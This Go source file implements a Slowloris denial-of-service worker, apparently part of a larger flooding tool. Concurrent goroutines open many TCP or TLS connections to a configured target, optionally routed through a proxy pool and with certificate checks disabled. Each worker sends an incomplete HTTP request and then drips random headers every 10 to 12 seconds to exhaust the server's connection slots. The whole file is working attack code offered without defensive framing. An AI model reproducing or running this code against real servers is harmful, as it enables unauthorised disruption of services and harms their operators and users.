package engine

import (
	"context"
	"crypto/tls"
	"fmt"
	"io"
	"net"
	"strconv"
	"time"
)

func (s *Session) startSlowloris(ctx context.Context, cfg Config) {
	for i := 0; i < cfg.Threads; i++ {
		s.wg.Add(1)
		go s.slowlorisWorker(ctx, cfg)
	}
}

func (s *Session) slowlorisDial(ctx context.Context, cfg Config) (net.Conn, error) {
	addr := net.JoinHostPort(cfg.Target, strconv.Itoa(cfg.Port))
	var (
		conn net.Conn
		err  error
	)
	if p := s.pool.Next(); p != nil {
		conn, err = dialViaProxy(ctx, p, addr)
	} else {
		d := &net.Dialer{Timeout: 10 * time.Second}
		conn, err = d.DialContext(ctx, "tcp", addr)
	}
	if err != nil {
		return nil, err
	}
	if cfg.UseTLS {
		tlsConn := tls.Client(conn, &tls.Config{
			ServerName:         cfg.Target,
			InsecureSkipVerify: true,
			NextProtos:         []string{"http/1.1"},
		})
		conn.SetDeadline(time.Now().Add(15 * time.Second))
		if err := tlsConn.HandshakeContext(ctx); err != nil {
			conn.Close()
			return nil, err
		}
		conn.SetDeadline(time.Time{})
		conn = tlsConn
	}
	return conn, nil
}

func (s *Session) slowlorisWorker(ctx context.Context, cfg Config) {
	defer s.wg.Done()
	r := newRand()

	path := cfg.Path
	if path == "" {
		path = "/"
	}
	host := cfg.HostHeader
	if host == "" {
		host = cfg.Target
	}

	for ctx.Err() == nil {
		if !s.lim.acquire(ctx) {
			return
		}
		conn, err := s.slowlorisDial(ctx, cfg)
		if err != nil {
			if ctx.Err() != nil {
				return
			}
			s.stats.errors.Add(1)
			if !sleepCtx(ctx, time.Second) {
				return
			}
			continue
		}

		s.stats.active.Add(1)
		req := fmt.Sprintf("GET %s HTTP/1.1\r\nHost: %s\r\n", path, host)
		conn.SetWriteDeadline(time.Now().Add(10 * time.Second))
		if _, err := io.WriteString(conn, req); err != nil {
			s.stats.errors.Add(1)
			conn.Close()
			s.stats.active.Add(^uint64(0))
			if !sleepCtx(ctx, time.Second) {
				return
			}
			continue
		}
		s.stats.sent.Add(1)
		s.stats.bytes.Add(uint64(len(req)))

		for {
			jitter := time.Duration(10+r.Intn(3)) * time.Second
			if !sleepCtx(ctx, jitter) {
				break
			}
			hdr := fmt.Sprintf("X-a: %d\r\n", r.Uint32())
			conn.SetWriteDeadline(time.Now().Add(10 * time.Second))
			if _, err := io.WriteString(conn, hdr); err != nil {
				s.stats.errors.Add(1)
				break
			}
			s.stats.sent.Add(1)
			s.stats.bytes.Add(uint64(len(hdr)))
		}

		conn.Close()
		s.stats.active.Add(^uint64(0))
	}
}
